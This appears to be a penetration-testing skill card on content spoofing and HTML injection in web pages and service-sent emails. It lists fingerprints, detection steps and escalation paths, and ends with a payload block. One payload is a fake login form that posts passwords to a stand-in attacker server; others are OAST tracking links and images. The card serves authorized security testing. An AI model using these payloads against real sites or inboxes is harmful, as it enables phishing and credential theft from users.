---
name: content-spoofing
description: Content spoofing and text/HTML injection without script execution. Injecting attacker-controlled text, markup, or dangling images into a trusted page or error message to mislead users (fake notices, phishing lures), distinct from XSS because no JavaScript runs. Triggers: reflected parameters rendered as text or HTML in error pages, unvalidated content in trusted site chrome. Use for injection that shapes what the victim reads; it escalates to XSS if script can execute.
---

# content-spoofing — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `content-spoofing-text-injection.md`

## Cross-references (full text lives in the sibling skill)

- `reflected-file-download.md` — primary home: `reflected-file-download` skill

## Cards

<!-- card:content-spoofing-text-injection.md -->
### ▸ Content spoofing (text & HTML injection)
*source: `methodology/cards/vuln/content-spoofing-text-injection.md`*

# Content spoofing (text & HTML injection)

`pentesting-web/content-spoofing-text-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-spoofing-text-injection.md)

> An attacker makes a trusted site (or an email it sends) display attacker-chosen text/HTML without JavaScript execution, enabling phishing, fake login forms and markup-based data theft.

## Fire when you see (fingerprints)
- Pages where a message comes from a parameter not a fixed list: ?error=, ?msg=, 404 pages echoing path, status/search pages printing the query in a sentence
- URL params/path segments rendered as a sentence
- User-controlled fields copied into service-sent emails: display name, first/last name, organization, team, workspace, project, invitation message, comment, ticket title, file name
- < and > returned unencoded in reflected output


## Detection
- Find every parameter/path segment shown as a sentence; replace with a long realistic message (phone, fake domain, urgent instruction) and check it renders fully and looks like a real site message
- If < and > come back unencoded, switch to HTML injection
- For emails: set target fields to marker HTML, trigger each email to a tester inbox, inspect received mail in a real client and raw source — vulnerable if markup renders (underline, link, OAST image request)


## Exploitation
- Text injection: application encodes correctly but still displays attacker text from URL/stored field (phishing primitive)
- HTML injection: inject links, images, styled text and a fake login form posting to attacker server on the trusted domain
- Email HTML/link injection: unencoded org/display name etc. inserted into service email templates lets attacker control part of a trusted email to any recipient


## Escalation
- If JavaScript runs -> XSS instead
- If markup is possible -> dangling-markup / scriptless injection to steal CSRF tokens
- Injected form abuses password autofill even under strict CSP (form-action)
- Impact grows on sensitive pages (login/payment/settings), when stored and shown to many users, or when service-sent to arbitrary emails


## Bypasses
- Reflected text that is escaped AND clearly marked as user input (as in many error messages) may be harmless — distinguish from exploitable context


## Payloads
```
http://vulnerablesite/suggestions.php?stockid=123&stockrecommendation=We+Really+Recommend+You+Sell+This+Stock+Now
?name=<h3>Please Enter Your Username and Password to Proceed:</h3><form method=POST action=http://attackerserver/login.php>...<input type=password name=password>...</form>
<a href="https://OAST.example/x">Click here to accept</a>
<u>evil.com</u>
<img src="https://OAST.example/pixel.png">
```


## Tools
- OAST/Burp Collaborator (image-pixel callback confirmation)


## Notes
- Content spoofing alone executes no JavaScript — impact is phishing/social-engineering unless escalated
- OpenObserve GHSA-3jpx-57gj-w458: HTML injection in organization invitation emails is a real-world example


## Related
- pentesting-web/xss-cross-site-scripting/README
- pentesting-web/dangling-markup-html-scriptless-injection/README
- pentesting-web/content-security-policy-csp-bypass (form-action)
- pentesting-web/email-injections (CRLF/SMTP header injection is a distinct issue)

---

